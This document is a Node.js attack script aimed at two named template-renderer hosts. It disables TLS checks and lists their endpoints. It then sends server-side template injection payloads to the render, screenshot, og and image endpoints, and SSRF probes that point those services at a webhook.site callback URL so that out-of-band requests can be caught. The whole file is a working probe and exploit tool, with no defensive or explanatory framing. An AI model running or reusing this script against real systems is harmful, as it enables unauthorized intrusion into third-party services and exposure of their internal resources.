process.env.NODE_TLS_REJECT_UNAUTHORIZED='0';
const https=require('https');
const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/render-ssrf';
const H1='template-renderer.stormtrade.dev', H2='template-renderer.upscale.stormtrade.dev';
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function req(tag,host,method,path,body,headers){
 return new Promise(res=>{
  const opts={host,port:443,path,method,rejectUnauthorized:false,headers:Object.assign({'user-agent':'Mozilla/5.0','accept':'*/*'},headers||{})};
  if(body)opts.headers['content-type']=opts.headers['content-type']||'application/json';
  const r=https.request(opts,resp=>{let d='';resp.on('data',c=>d+=c);resp.on('end',()=>{console.log('PROBE',tag,host,method,path,'STATUS',resp.statusCode,'LEN',d.length,'CT',resp.headers['content-type']||'-','LOC',resp.headers['location']||'-','BODY',d.slice(0,260).replace(/\n/g,' '));res();});});
  r.on('error',e=>{console.log('PROBE',tag,'ERR',String(e).slice(0,150));res();});
  r.setTimeout(15000,()=>{r.destroy();console.log('PROBE',tag,'TIMEOUT');res();});
  if(body)r.write(typeof body==='string'?body:JSON.stringify(body));
  r.end();
 });
}
(async()=>{
 const paths=['/','/docs','/health','/healthz','/metrics','/openapi.json','/api-docs','/swagger','/version','/api','/v1','/render','/screenshot','/og','/image','/certificate'];
 for(const p of paths){await req('GET',H1,'GET',p);await sleep(1200);}
 for(const p of ['/','/docs','/health','/render']){await req('GET',H2,'GET',p);await sleep(1200);}
 const ssti='{{7*7}} ${7*7} <%= 7*7 %>';
 for(const p of ['/render','/screenshot','/og','/image','/certificate']){
  await req('POST',H1,'POST',p,{template:ssti,html:ssti,url:WH,imageUrl:WH,text:ssti});await sleep(1200);
 }
 for(const p of ['/?url='+encodeURIComponent(WH),'/render?url='+encodeURIComponent(WH),'/screenshot?url='+encodeURIComponent(WH),'/og?url='+encodeURIComponent(WH)]){
  await req('GETSSRF',H1,'GET',p);await sleep(1200);
 }
})();
